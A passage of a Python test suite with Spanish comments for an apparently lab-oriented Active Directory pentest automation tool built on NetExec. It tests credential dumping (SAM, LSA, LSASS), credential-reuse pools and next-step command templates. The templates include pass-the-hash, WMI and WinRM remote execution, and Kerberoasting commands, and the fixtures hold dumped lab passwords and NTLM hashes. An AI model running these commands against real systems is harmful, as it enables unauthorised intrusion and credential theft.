        _dres_opsec = _fp("reuse", "test", [445])
        _dump_sam_lsa(_dres_opsec, "FAKE_NXC", "10.129.4.104", "bob", "HTB_@cademy_stdnt!")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert any(s == "media" and "artefacto" in t and "disco" in t for s, t in _dres_opsec["findings"])

    # _dump_sam_lsa con el volcado LSA REAL (_lsa_real, MS01/INLANEFREIGHT): comprueba de punta a
    # punta que SOLO la credencial cleartext de tpetty entra al pool (con el prefijo 'DOMINIO\\'
    # QUITADO para que nxc la reacepte), y que ni los DCC2 ni los secretos de la cuenta de máquina
    # MS01$ se cuelan — justo el botín que se perdía y la basura que reventaba la fase.
    # SAM REAL del mismo MS01 (Guest/DefaultAccount/WDAGUtilityAccount — integradas, deshabilitadas):
    # NINGUNA debe acabar en la cadena de reutilización (el bug de ruido: se reprobaban por
    # winrm/wmi/smb/rdp sin poder autenticar), y la contraseña vacía de las integradas NO es 'critica'.
    _sam_real = (
        "SMB  172.16.6.50  445  MS01  [*] Dumping SAM hashes\n"
        "SMB  172.16.6.50  445  MS01  Administrator:500:aad3b435b51404eeaad3b435b51404ee:bdaffbfe64f1fc646a3353be1c2c3c99:::\n"
        "SMB  172.16.6.50  445  MS01  Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n"
        "SMB  172.16.6.50  445  MS01  DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n"
        "SMB  172.16.6.50  445  MS01  WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:4b4ba140ac0767077aee1958e7f78070:::\n"
        "SMB  172.16.6.50  445  MS01  [+] Added 4 SAM hashes to the database\n"
    )
    def _fake_dump_real(cmd, timeout=None, quiet=False, **kw):
        if "--sam" in cmd:
            return 0, _sam_real
        if "--lsa" in cmd:
            return 0, _lsa_real
        if "-M" in cmd and "lsassy" in cmd:
            return 0, _lsassy_out   # mssqlsvc en claro + jmontgomery solo con hash (fixture ya definido arriba)
        if "-M" in cmd and "iis" in cmd:
            return 0, "SMB  172.16.6.50  445  MS01  [-] appcmd.exe not found, this module is not applicable\n"
        if "-M" in cmd and ("gpp_autologin" in cmd or "runasppl" in cmd):
            return 0, ""   # batched loot/detección: vacío ⇒ ningún módulo tiene hallazgo
        raise AssertionError(f"comando inesperado: {cmd}")
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_dump_real
    _pool_real, _dres_real = [], _fp("reuse", "t", [445])
    try:
        _dump_sam_lsa(_dres_real, "FAKE_NXC", "172.16.6.50", "svc_sql", "lucky7", pool=_pool_real)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    # SOLO la cleartext de tpetty entra al pool (sin prefijo DOMINIO\). Administrator(500) tiene
    # hash real pero NO vacío → su hash sí se pondría al pool; Guest/DefaultAccount(vacío) y
    # WDAGUtilityAccount(integrada) NO.
    assert {"user": "tpetty", "secret": "Sup3rS3cur3D0m@inU2eR", "is_hash": False} in _pool_real
    assert any(c["user"] == "Administrator" and c["is_hash"] for c in _pool_real)       # 500: hash real, sí
    assert not any(c["user"] in ("Guest", "DefaultAccount", "WDAGUtilityAccount") for c in _pool_real)
    assert not any(c["secret"] == _NT_HASH_EMPTY for c in _pool_real)                   # el hash de pass vacía nunca
    assert any(s == "critica" and "tpetty" in t and "Sup3rS3cur3D0m@inU2eR" in t for s, t in _dres_real["findings"])
    assert any(s == "alta" and "MSCache" in t for s, t in _dres_real["findings"])       # DCC2 reportado como crackeable
    assert any(s == "alta" and "cuenta de máquina" in t for s, t in _dres_real["findings"])
    assert any("hashcat -m 2100" in n for n in _dres_real["next"])                      # next-step de crackeo MSCache
    # Guest/DefaultAccount con hash vacío: 'info', nunca 'critica' (antes eran 2 falsos critica/host)
    assert not any(s == "critica" and ("Guest" in t or "DefaultAccount" in t) for s, t in _dres_real["findings"])
    assert any(s == "info" and "DefaultAccount" in t and "DESHABILITADA" in t for s, t in _dres_real["findings"])
    # lsassy (misma llamada, _lsassy_out): sesión activa de mssqlsvc (en claro) y jmontgomery
    # (solo hash) — AMBAS 'critica' (es LSASS: cualquiera de las dos es una sesión de dominio
    # viva), y AMBAS al pool de retroalimentación con is_hash correcto para cada una.
    assert any(s == "critica" and "mssqlsvc" in t and "D@ta_bAse_adm1n!" in t for s, t in _dres_real["findings"])
    assert any(s == "critica" and "jmontgomery" in t
               and "aad3b435b51404eeaad3b435b51404ee:7a21990fcd3d759941e45c490f143d5f" in t
               for s, t in _dres_real["findings"])
    assert any(c["user"] == "mssqlsvc" and c["secret"] == "D@ta_bAse_adm1n!" and not c["is_hash"] for c in _pool_real)
    assert any(c["user"] == "jmontgomery" and c["is_hash"]
               and c["secret"] == "aad3b435b51404eeaad3b435b51404ee:7a21990fcd3d759941e45c490f143d5f"
               for c in _pool_real)
    # sin '[OPSEC]' en este fixture → sin el hallazgo de artefacto dejado atrás
    assert not any(s == "media" and "artefacto" in t for s, t in _dres_real["findings"])

    # PrintNightmare (TEMA 7): con esta credencial YA Pwn3d! (admin), el módulo SIEMPRE dice
    # 'Vulnerable' (RPC_E_ACCESS_DENIED → 'Not vulnerable' solo lo da un usuario SIN privilegios,
    # confirmado en el código fuente real de nxc/modules/printnightmare.py) — NO debe marcarse
    # 'critica' ni sugerir el exploit automáticamente (falso positivo sistemático con cualquier
    # admin), sino 'info' + next-step para repetir SIN privilegios.
    _real_nxcbin_pn, _real_rc_pn = nxc_bin, run_capture

    def _fake_pn(cmd, timeout=None, quiet=False, **kw):
        if "printnightmare" in cmd:
            return 0, _nxl("printnightmare", "Vulnerable, next step https://github.com/ly4k/PrintNightmare")
        return 0, ""   # --sam/--lsa/lsassy/iis/lote 1: vacío, sin hallazgos de por medio
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_pn
    _pn_res = _fp("reuse", "t", [445])
    try:
        _dump_sam_lsa(_pn_res, "FAKE_NXC", "10.0.0.9", "jdoe", "Adm1nPass!")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_pn, _real_rc_pn
    assert not any(s == "critica" and "PrintNightmare" in t for s, t in _pn_res["findings"]), _pn_res["findings"]
    assert any(s == "info" and "PrintNightmare" in t and "NO CONCLUYENTE" in t and "jdoe" in t
               for s, t in _pn_res["findings"]), _pn_res["findings"]
    assert any("SIN_privilegios" in n and "-M printnightmare" in n for n in _pn_res["next"]), _pn_res["next"]
    assert not any("ly4k/PrintNightmare" in n for n in _pn_res["next"]), _pn_res["next"]   # sin sugerir el exploit automático

    # _pool_add deduplica
    _pp = []
    _pool_add(_pp, "a", "b", False); _pool_add(_pp, "a", "b", False); _pool_add(_pp, "a", "b", True)
    assert len(_pp) == 2 and not _pp[0]["is_hash"] and _pp[1]["is_hash"]

    # _pool_add descarta entradas con un byte NUL (caso real: --lsa devolvió
    # 'INLANEFREIGHT.LOCAL\x00/tpetty' como "usuario" — un artefacto binario del volcado, no una
    # credencial — y _reuse_chain lo pasaba tal cual a subprocess.run(), que revienta con
    # 'ValueError: embedded null byte' y tiraba TODA la fase 5d del objetivo).
    _ppnul = []
    _pool_add(_ppnul, "INLANEFREIGHT.LOCAL\x00/tpetty", "secreto", False)
    _pool_add(_ppnul, "usuario_sano", "secreto\x00binario", True)
    assert _ppnul == []
    _pool_add(_ppnul, "usuario_sano", "secreto_normal", False)
    assert len(_ppnul) == 1

    # _stash_valid_cred: contraseña y hash se guardan APARTE (_valid_cred/_valid_cred_hash — cada
    # una con sus propias plantillas de next-step, ver _fill_cred_placeholder), nunca mezcladas;
    # una credencial admin NO se deja pisar por una simplemente válida llegada después (pero si no
    # hay admin, la última gana) — la misma regla se aplica a cada vía por separado.
    _svc_res = _fp("reuse-smb", "x", [445])
    _stash_valid_cred(_svc_res, "bob", "hunter2", False)              # válida normal
    assert _svc_res["_valid_cred"] == ("bob", "hunter2") and _svc_res["_valid_cred_admin"] is False
    _stash_valid_cred(_svc_res, "hashuser", "aad3b435b51404ee", True)  # hash → va a _valid_cred_hash, NO toca _valid_cred
    assert _svc_res["_valid_cred"] == ("bob", "hunter2")
    assert _svc_res["_valid_cred_hash"] == ("hashuser", "aad3b435b51404ee") and _svc_res["_valid_cred_hash_admin"] is False
    _stash_valid_cred(_svc_res, "alice", "Sup3rS3cur3", False, admin=False)  # no-admin → SÍ pisa (no hay admin aún)
    assert _svc_res["_valid_cred"] == ("alice", "Sup3rS3cur3")
    _stash_valid_cred(_svc_res, "root_admin", "Adm1nPass", False, admin=True)  # admin → gana
    assert _svc_res["_valid_cred"] == ("root_admin", "Adm1nPass") and _svc_res["_valid_cred_admin"] is True
    _stash_valid_cred(_svc_res, "mallory", "otra", False, admin=False)  # no-admin NO pisa ya-admin
    assert _svc_res["_valid_cred"] == ("root_admin", "Adm1nPass")

    # _fill_cred_placeholder: caso real exacto (screenshot del operador) — AB920:weasal dio
    # Pwn3d! por WinRM en el footprint 'reuse-winrm' (dict APARTE del anónimo 'winrm', que ya
    # llevaba next-steps con el placeholder sin rellenar desde ANTES de que esa credencial
    # existiera). Cubre las 4 formas de placeholder que aparecen en next-steps reales:
    # '-u USER -p PASS' (evil-winrm/nxc), 'USER:PASS' (wmiexec/GetUserSPNs), '/u:USER /p:PASS'
    # (xfreerdp) y "USER:'PASS'" (soapy). Prioriza la credencial ADMIN sobre una simplemente
    # válida de otro protocolo, y nunca deja la metadata '_valid_cred*' filtrarse al informe.
    _fc_anon = _fp("winrm", "WinRM", [5985])
    _fc_anon["next"] = [
        "evil-winrm -i 172.16.7.50 -u USER -p PASS   # shell cuando tengas credenciales válidas",
        "impacket-wmiexec DOMINIO/USER:PASS@172.16.7.50   # RCE por WMI",
        "xfreerdp /v:172.16.7.50 /u:USER /p:PASS +clipboard /cert:ignore   # conectar con credenciales",
        "SOAPy inlanefreight.local/USER:'PASS'@172.16.7.50 --users   # recolección ADWS",
        "nxc winrm 172.16.7.50 -u users.txt -p pass.txt --continue-on-success   # validar LISTA (no debe tocarse)",
    ]
    _fc_lowpriv = _fp("reuse-smb", "x", [445])
    _stash_valid_cred(_fc_lowpriv, "svc_sql", "lucky7", False, admin=False)
    _fc_admin = _fp("reuse-winrm", "x", [5985])
    _fc_admin["findings"].append(("critica", "WINRM: credencial aportada «AB920:weasal» da acceso de ADMINISTRADOR (Pwn3d!)"))
    _stash_valid_cred(_fc_admin, "AB920", "weasal", False, admin=True)
    _fc_fps = [_fc_anon, _fc_lowpriv, _fc_admin]
    _fill_cred_placeholder(_fc_fps)
    assert _fc_anon["next"][0] == "evil-winrm -i 172.16.7.50 -u AB920 -p weasal   # shell cuando tengas credenciales válidas", _fc_anon["next"][0]
    assert "AB920:weasal" in _fc_anon["next"][1], _fc_anon["next"][1]
    assert "/u:AB920 /p:weasal" in _fc_anon["next"][2], _fc_anon["next"][2]
    assert "AB920:weasal" in _fc_anon["next"][3], _fc_anon["next"][3]   # #70: shlex.quote; sin caracteres raros, sin comillas
    assert "USER" not in _fc_anon["next"][4] and "users.txt" in _fc_anon["next"][4]  # placeholder de LISTA intacto
    assert not any("svc_sql" in n for n in _fc_anon["next"])     # gana AB920 (admin), no svc_sql (no-admin)
    for _fpr in _fc_fps:                                          # metadata interna NUNCA filtra al informe
        assert "_valid_cred" not in _fpr and "_valid_cred_admin" not in _fpr
        assert "_valid_cred_hash" not in _fpr and "_valid_cred_hash_admin" not in _fpr

    # _fill_cred_placeholder: los dos next-steps GENÉRICOS de roasting que fp_ldap deja en el
    # footprint ANÓNIMO ('DOMINIO/USER:PASS -request ... # AS-REP roast (con creds)'/'#
    # Kerberoast (con creds)') se QUITAN (no se rellenan) en cuanto hay una credencial real:
    # _creds_enum YA ejecutó el roasting de verdad con esa credencial (con '-k' si hizo falta),
    # así que el placeholder relleno a ciegas (SIN '-k') es, en el mejor caso, redundante y en
    # el peor, un next-step roto (bug real, HTB Cicada — ver _fill_cred_placeholder). Otro
    # GetNPUsers que NO es este placeholder exacto (p. ej. uno '-no-pass' de RID cycling) debe
    # sobrevivir intacto — solo se filtra por el texto EXACTO del comentario fijo.
    _fc_roast = _fp("ldap", "LDAP", [389])
    _fc_roast["next"] = [
        "impacket-GetNPUsers DOMINIO/USER:PASS -request -dc-ip 10.129.1.255 -outputfile asrep.txt   # AS-REP roast (con creds): cuentas sin preauth → hash crackeable",
        "impacket-GetUserSPNs DOMINIO/USER:PASS -request -dc-ip 10.129.1.255 -outputfile kerb.txt   # Kerberoast (con creds): cuentas con SPN → hash crackeable",
        "impacket-GetNPUsers cicada.vl/ -usersfile ad_users.txt -no-pass -dc-ip 10.129.1.255   # AS-REP roast de RID cycling (debe sobrevivir)",
    ]
    _stash_valid_cred(_fc_roast, "Rosie.Powell", "Cicada123", False)
    _fill_cred_placeholder([_fc_roast])
    assert not any("AS-REP roast (con creds)" in n or "Kerberoast (con creds)" in n for n in _fc_roast["next"]), _fc_roast["next"]
    assert any("RID cycling" in n for n in _fc_roast["next"]), _fc_roast["next"]   # el -no-pass no se toca

    # Regresión #M9: _strip_redundant_roast_suggestions (llamada desde main() cuando ya hay
    # credencial real) solo filtraba las DOS variantes de fp_ldap ("con creds") — las de
    # _smb_ad_enum/fp_kerberos ("con credenciales válidas"/"Kerberoasting (con credenciales
    # válidas)") sobrevivían y _fill_cred_placeholder las rellenaba SIN '-k', el mismo comando
    # roto que todo el bloque existe para evitar.
    _m9_fp = _fp("kerberos", "Kerberos", [])
    _m9_fp["next"] = [
        "impacket-GetNPUsers DOMINIO/USER:PASS -request -dc-ip 1.2.3.4 -outputfile asrep.txt   # AS-REP roast (con credenciales válidas)",
        "impacket-GetUserSPNs DOMINIO/USER:PASS -request -dc-ip 1.2.3.4 -outputfile kerb.txt   # Kerberoast (con credenciales válidas)",
        "impacket-GetUserSPNs DOMINIO/USER:PASS -dc-ip 1.2.3.4 -request   # Kerberoasting (con credenciales válidas)",
        "impacket-GetNPUsers cicada.vl/ -usersfile ad_users.txt -no-pass -dc-ip 1.2.3.4   # debe sobrevivir",
    ]
    _strip_redundant_roast_suggestions([_m9_fp])
    assert _m9_fp["next"] == ["impacket-GetNPUsers cicada.vl/ -usersfile ad_users.txt -no-pass -dc-ip 1.2.3.4   # debe sobrevivir"]
    # Sin ninguna credencial real (best=None), el placeholder se queda intacto — sigue siendo la
    # única guía disponible para el operador en ese caso.
    _fc_noroast = _fp("ldap", "LDAP", [389])
    _fc_noroast["next"] = list(_fc_roast["next"][:0]) + [
        "impacket-GetNPUsers DOMINIO/USER:PASS -request -dc-ip 10.129.1.255 -outputfile asrep.txt   # AS-REP roast (con creds): cuentas sin preauth → hash crackeable"]
    _fill_cred_placeholder([_fc_noroast])
    assert any("AS-REP roast (con creds)" in n for n in _fc_noroast["next"]), _fc_noroast["next"]

    # DC sin NTLM (la credencial solo entró por Kerberos): los next-steps que la usan llevan '-k' (o el
    # flujo getTGT en WinRM) y los anónimos / "si aún no tienes credenciales" desaparecen.
    _krb_fp = _fp("smb", "SMB", [445])
    _krb_fp["steps"] = [{"cmd": "nxc smb 10.0.0.9", "ok": False, "note": "",
                         "output": "SMB 10.0.0.9 445 DC [*] x (name:DC) (domain:corp.htb) (NTLM:False)"}]
    _krb_fp["next"] = [
        "nxc smb 10.0.0.9 -u USER -p PASS -x whoami   # ejecución remota",
        "impacket-wmiexec corp.htb/USER:PASS@10.0.0.9   # RCE por WMI",
        "evil-winrm -i 10.0.0.9 -u USER -p PASS   # shell cuando tengas credenciales válidas",
        "ldapsearch -x -H ldap://10.0.0.9 -b DC=corp,DC=htb   # volcado anónimo del árbol",
        "nxc smb 10.0.0.9 -u '' -p '' -M timeroast   # hashes por NTP",
        "smbclient -N -L //10.0.0.9   # sesión nula",
        "impacket-GetNPUsers corp.htb/ -usersfile u.txt -no-pass   # AS-REP (si la Fase 5d aún no tiene credenciales)",
        "nxc ssh 10.0.0.9 -u bob -p 'S3 cr' -x id   # ssh no habla Kerberos",
    ]
    _krb_reuse = _fp("reuse-smb", "x", [445])
    _krb_reuse["findings"] = [("alta", "SMB: STATUS_NOT_SUPPORTED con NTLM, pero «bob» SÍ es una credencial VÁLIDA por Kerberos — x")]
    _stash_valid_cred(_krb_reuse, "bob", "S3 cr", False)
    _fill_cred_placeholder([_krb_fp, _krb_reuse])
    _kn = _krb_fp["next"]
    assert _kn[0] == "nxc smb 10.0.0.9 -u bob -p 'S3 cr' -k -x whoami   # ejecución remota", _kn
    assert _kn[1] == "impacket-wmiexec -k 'corp.htb/bob:S3 cr'@dc.corp.htb -dc-ip 10.0.0.9   # RCE por WMI" \
        or _kn[1] == "impacket-wmiexec -k corp.htb/bob:'S3 cr'@dc.corp.htb -dc-ip 10.0.0.9   # RCE por WMI", _kn[1]
    assert _kn[2].startswith("impacket-getTGT 'corp.htb/bob:S3 cr' && KRB5CCNAME=bob.ccache "
                             "evil-winrm -i dc.corp.htb -r CORP.HTB"), _kn[2]
    assert _kn[3] == "nxc smb 10.0.0.9 -u bob -p 'S3 cr' -k -M timeroast   # hashes por NTP", _kn
    assert _kn[4] == "nxc ssh 10.0.0.9 -u bob -p 'S3 cr' -x id   # ssh no habla Kerberos" and len(_kn) == 5, _kn
    assert _kerberos_step(_kn[0], ["bob"], "dc.corp.htb", "corp.htb") == _kn[0]   # idempotente
    assert _kerberos_step("nxc smb 10.0.0.9 -u bobby -p x", ["bob"], None, None) == "nxc smb 10.0.0.9 -u bobby -p x"
    # Sin Kerberos obligatorio no se añade '-k'; la nota condicional se cae al pintar si el comando ya
    # lleva la credencial, y se mantiene si sigue siendo plantilla.
    assert _split_cmd("evil-winrm -i h -u a -p b   # shell cuando tengas credenciales válidas")[1] == "shell"
    assert "cuando tengas" in _split_cmd("evil-winrm -i h -u USER -p PASS   # shell cuando tengas credenciales válidas")[1]
    assert _cmds_for("LDAP: credencial aportada válida — «bob»",
                     ["ldapsearch -x -H ldap://h -b DC=a   # anónimo", "nxc ldap h -u bob -p x --users"]) \
        == ["nxc ldap h -u bob -p x --users"]

    # Pass-the-hash (operator-reported: Administrator con -H tras backup_operator→DCSync, Pwn3d!
    # confirmado por LDAP/SMB/WINRM/WMI, pero el informe no daba NINGÚN comando para conectarse —
    # ni evil-winrm, ni wmiexec, ni xfreerdp — porque _stash_valid_cred descartaba CUALQUIER hash
    # sin más). Cubre las 4 plantillas reales con hash: '-u USER -H HASH' (evil-winrm/nxc smb -x),
    # '/u:USER /pth:HASH' (xfreerdp) y '-hashes :HASH DOMINIO/USER@' (impacket-wmiexec, el único
    # con el hash y el usuario en partes SEPARADAS del comando, no pegadas como 'USER:PASS').
    _fh_anon = _fp("winrm", "WinRM", [5985])
    _fh_anon["next"] = [
        "evil-winrm -i 172.16.7.50 -u USER -p PASS   # shell cuando tengas credenciales válidas",
        "evil-winrm -i 172.16.7.50 -u USER -H HASH   # shell con hash NTLM (pass-the-hash)",
        "impacket-wmiexec DOMINIO/USER:PASS@172.16.7.50   # RCE por WMI",
        "impacket-wmiexec -hashes :HASH DOMINIO/USER@172.16.7.50   # RCE por WMI con hash NTLM (pass-the-hash)",
        "xfreerdp /v:172.16.7.50 /u:USER /p:PASS +clipboard /cert:ignore   # conectar con credenciales",
        "xfreerdp /v:172.16.7.50 /u:USER /pth:HASH +clipboard /cert:ignore   # conectar con hash NTLM (pass-the-hash)",
        "nxc smb 172.16.7.50 -u USER -H HASH -x whoami   # ejecución remota con hash NTLM",
    ]
    _fh_admin = _fp("reuse-ldap", "x", [389])
    _stash_valid_cred(_fh_admin, "Administrator", "8982babd4da89d33210779a6c5b078bd", True, admin=True)
    _fill_cred_placeholder([_fh_anon, _fh_admin])
    # P3 simétrico: solo hay HASH (sin plaintext) → las líneas de CONTRASEÑA con placeholder se
    # ELIMINAN (el operador no tiene contraseña que poner); quedan solo las PtH, con usuario y hash
    # reales. Antes se dejaban intactas, camufladas entre los comandos ya rellenados con el hash.
    assert not any(tok in n for n in _fh_anon["next"]
                   for tok in ("-u USER -p PASS", "DOMINIO/USER:PASS@", "/u:USER /p:PASS")), _fh_anon["next"]
    assert not any("USER" in n or "HASH" in n for n in _fh_anon["next"]), _fh_anon["next"]   # nada queda con placeholder
    _fh_join = "\n".join(_fh_anon["next"])
    assert "evil-winrm -i 172.16.7.50 -u Administrator -H 8982babd4da89d33210779a6c5b078bd   # shell con hash NTLM (pass-the-hash)" in _fh_join, _fh_anon["next"]
    assert "impacket-wmiexec -hashes :8982babd4da89d33210779a6c5b078bd DOMINIO/Administrator@172.16.7.50   # RCE por WMI con hash NTLM (pass-the-hash)" in _fh_join, _fh_anon["next"]
    assert "xfreerdp /v:172.16.7.50 /u:Administrator /pth:8982babd4da89d33210779a6c5b078bd +clipboard /cert:ignore" in _fh_join, _fh_anon["next"]
    assert "nxc smb 172.16.7.50 -u Administrator -H 8982babd4da89d33210779a6c5b078bd -x whoami   # ejecución remota con hash NTLM" in _fh_join, _fh_anon["next"]
    for _fpr in (_fh_anon, _fh_admin):
        assert "_valid_cred_hash" not in _fpr and "_valid_cred_hash_admin" not in _fpr

    # P3 primario (bug real Sauna): solo PLAINTEXT confirmado (fsmith:Thestrokes23), ningún hash →
    # la línea '-u USER -H HASH' (pass-the-hash) se ELIMINA, no se deja con placeholder. La de
    # contraseña se rellena con la credencial real.
    _fp3 = _fp("winrm", "WinRM", [5985])
    _fp3["next"] = [
        "evil-winrm -i 10.129.95.180 -u USER -p PASS   # shell cuando tengas credenciales válidas",
        "evil-winrm -i 10.129.95.180 -u USER -H HASH   # shell con hash NTLM (pass-the-hash)",
        "nxc smb 10.129.95.180 -u USER -H HASH -x whoami   # ejecución remota con hash NTLM",
    ]
    _fp3_admin = _fp("reuse-winrm", "x", [5985])
    _stash_valid_cred(_fp3_admin, "fsmith", "Thestrokes23", False, admin=True)
    _fill_cred_placeholder([_fp3, _fp3_admin])
    assert _fp3["next"] == ["evil-winrm -i 10.129.95.180 -u fsmith -p Thestrokes23   # shell cuando tengas credenciales válidas"], _fp3["next"]
    assert not any("-H HASH" in n for n in _fp3["next"]), _fp3["next"]   # ninguna línea PtH sin hash real

    # P3 anónimo: sin NINGUNA credencial, el 'menú' de contraseña se mantiene (guía) pero las
    # variantes PtH se van igual (tampoco ejecutables sin hash).
    _fp3b = _fp("winrm", "WinRM", [5985])
    _fp3b["next"] = ["evil-winrm -i 10.0.0.9 -u USER -p PASS   # cuando tengas credenciales",
                     "evil-winrm -i 10.0.0.9 -u USER -H HASH   # con hash NTLM (pass-the-hash)"]
    _fill_cred_placeholder([_fp3b])
    assert _fp3b["next"] == ["evil-winrm -i 10.0.0.9 -u USER -p PASS   # cuando tengas credenciales"], _fp3b["next"]
    # #70: una contraseña con ESPACIO/'/$ se quota en TODAS las formas (xfreerdp/SOAPy/impacket),
    # no solo en -u/-p — antes rompía esos comandos al pegarlos.
    _fc70 = {"proto": "winrm", "ports": [5985], "steps": [], "findings": [], "missing": [],
             "next": ["xfreerdp /v:ip /u:USER /p:PASS", "impacket-wmiexec DOMINIO/USER:PASS@ip",
                      "SOAPy dom/USER:'PASS'@ip --users"]}
    _stash_valid_cred(_fc70, "bob", "pa ss!", False, admin=True)
    _fill_cred_placeholder([_fc70])
    for _n in _fc70["next"]:
        assert "USER" not in _n and "PASS" not in _n, _n           # placeholders rellenados
        assert "'pa ss!'" in _n, _n                                # el espacio va quoteado en cada forma

    # Sin ninguna credencial confirmada en todo el run: no toca nada (deja los placeholders tal cual).
    _fc_noop = _fp("winrm", "WinRM", [5985])
    _fc_noop["next"] = ["evil-winrm -i 10.0.0.1 -u USER -p PASS"]
    _fill_cred_placeholder([_fc_noop])
    assert _fc_noop["next"] == ["evil-winrm -i 10.0.0.1 -u USER -p PASS"]

    # --hide-secrets: por defecto el secreto APORTADO se muestra en claro ('***' solo con el
    # flag) en las vistas previas de comando. Los hallazgos de credencial VÁLIDA y los quick-wins
    # ya salen en claro de todos modos (botín, no input) y --hide-secrets no los toca.
    assert SHOW_SECRETS is True                                    # default: en claro
    assert _sec_disp("charlie1") == "charlie1" and _sec_disp("p a") == "'p a'"
    assert _sec_disp("h", is_hash=True) == ":h"        # bloodyAD pass-the-hash '-p :hash' (shlex no cita ':h')
    assert _cred_note("CT059", "charlie1") == "CT059:charlie1"
    assert _url_sec("charlie1", False) == "charlie1" and _url_sec("h", True) == ""
    assert _env_pw_note("MYSQL_PWD", "charlie1") == "  (MYSQL_PWD=charlie1)"
    globals()["SHOW_SECRETS"] = False
    try:
        assert _sec_disp("charlie1") == "'***'" and _sec_disp("") == "''"
        assert _sec_disp("h", is_hash=True) == "':***'"
        assert _cred_note("CT059", "charlie1") == "CT059:***" and _cred_note("CT059", "") == "CT059:∅"
        assert _url_sec("charlie1", False) == "***" and _url_sec("h", True) == "" and _url_sec("", False) == ""
        assert _env_pw_note("MYSQL_PWD", "charlie1") == "  (MYSQL_PWD=***)" and _env_pw_note("MYSQL_PWD", "") == ""
    finally:
        globals()["SHOW_SECRETS"] = True

    # _loot_reuse_cmd: reutilización de credencial/hash SAQUEADO (SAM/LSA/LSASS/apps). El usuario
    # va SIN el prefijo de dominio (nxc lo infiere); contraseña por '-p', hash por '-H'; respeta
    # --hide-secrets. Es el comando que quick_wins debe enseñar junto al hallazgo, no los 1ºs del pool.
    _lr = _loot_reuse_cmd("INLANEFREIGHT\\tpetty", "Winter2024", "10.10.10.5")
    assert _lr.startswith("nxc smb 10.10.10.5 -u tpetty -p Winter2024") and "--continue-on-success" in _lr, _lr
    _lrh = _loot_reuse_cmd("svc", "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0", "10.0.0.1", is_hash=True)
    assert _lrh.startswith("nxc smb 10.0.0.1 -u svc -H aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0"), _lrh
    assert "-p ''" in _loot_reuse_cmd("Guest", "", "10.0.0.1")   # contraseña vacía → '-p '''
    globals()["SHOW_SECRETS"] = False
    try:
        assert "-p '***'" in _loot_reuse_cmd("u", "s3cr3t", "10.0.0.1")           # pass enmascarada
        assert "-H ***" in _loot_reuse_cmd("u", "deadbeef", "10.0.0.1", is_hash=True)  # hash enmascarado
    finally:
        globals()["SHOW_SECRETS"] = True

    # _cred_use_cmd: USO de una credencial VÁLIDA según protocolo — forma correcta por servicio.
    assert _cred_use_cmd("winrm", "10.0.0.1", "admin", "P@ss").startswith("evil-winrm -i 10.0.0.1 -u admin -p P@ss")
    assert _cred_use_cmd("winrm", "10.0.0.1", "admin", "aabbcc", is_hash=True).startswith("evil-winrm -i 10.0.0.1 -u admin -H aabbcc")
    # puerto no-estándar (TEMA 7, "puertos fijos en comandos sugeridos"): antes se ignoraba por
    # completo aquí (el próximo-paso de una credencial YA CONFIRMADA), a diferencia de fp_winrm
    # (el footprint SIN credencial), que ya lo hacía bien — mismo patrón '-S'/'-P' que ese.
    assert _cred_use_cmd("winrm", "10.0.0.1", "admin", "P@ss", port=5986) == "evil-winrm -i 10.0.0.1 -S -u admin -p P@ss   # shell interactiva por WinRM con la credencial confirmada"
    assert _cred_use_cmd("winrm", "10.0.0.1", "admin", "P@ss", port=15985) == "evil-winrm -i 10.0.0.1 -P 15985 -u admin -p P@ss   # shell interactiva por WinRM con la credencial confirmada"
    assert _cred_use_cmd("winrm", "10.0.0.1", "admin", "P@ss", port=5985) == _cred_use_cmd("winrm", "10.0.0.1", "admin", "P@ss")   # puerto por defecto: igual que sin pasarlo
    # _cred_use_cmd(use_krb=True, winrm): nxc winrm NO sabe hablar Kerberos (ver
    # _winrm_ntlm_only_indeterminate) — sugerir 'nxc winrm … -k' sería un next-step roto (SIEMPRE
    # falla con 'only support NTLM'). evil-winrm SÍ, vía ticket (confirmado en vivo, HTB Voleur):
    # impacket-getTGT + KRB5CCNAME + evil-winrm -r REALM. OJO: se usa la variable, no '-K' (solo desde la 3.9); lee el
    # ticket del env var KRB5CCNAME (ya exportado) y el principal sale del ticket, así que tampoco
    # lleva '-u' (antes se emitían ambos → el one-liner moría con OptionParser InvalidOption).
    _wkrb = _cred_use_cmd("winrm", "10.129.232.130", "svc_winrm", "AFireInsidedeOzarctica980219afi",
                          use_krb=True, domain="voleur.htb", dc_host="dc.voleur.htb")
    assert "impacket-getTGT voleur.htb/svc_winrm:AFireInsidedeOzarctica980219afi" in _wkrb, _wkrb
    assert "export KRB5CCNAME=svc_winrm.ccache" in _wkrb, _wkrb
    assert "evil-winrm -i dc.voleur.htb -r VOLEUR.HTB" in _wkrb, _wkrb
    assert "-K " not in _wkrb and "-u svc_winrm" not in _wkrb, _wkrb   # flags inválidos/redundantes eliminados
    assert _wkrb.startswith("impacket-getTGT"), _wkrb   # ya NO es 'nxc winrm … -k' (comando roto, ver arriba)
    _wkrb_h = _cred_use_cmd("winrm", "10.0.0.1", "adm", "aabbcc", is_hash=True, use_krb=True, domain="x.local")
    assert "impacket-getTGT x.local/adm -hashes :aabbcc" in _wkrb_h, _wkrb_h
    _wkrb_noip = _cred_use_cmd("winrm", "10.0.0.1", "adm", "pw", use_krb=True)   # sin domain/dc_host: placeholders
    assert "impacket-getTGT DOMINIO/adm:pw" in _wkrb_noip and "-i 10.0.0.1 " in _wkrb_noip, _wkrb_noip
    # _impacket_hashes: normaliza al 'LM:NT' que impacket parte por ':'. Un NT suelto (lo normal de
    # los dumps SAM/LSASS que alimentan el pool) recibe el LM vacío; un 'LM:NT' ya formateado (lo que
    # el operador puede pasar por --hash) se deja igual — anteponer otro LM daría 3 trozos y reventaría
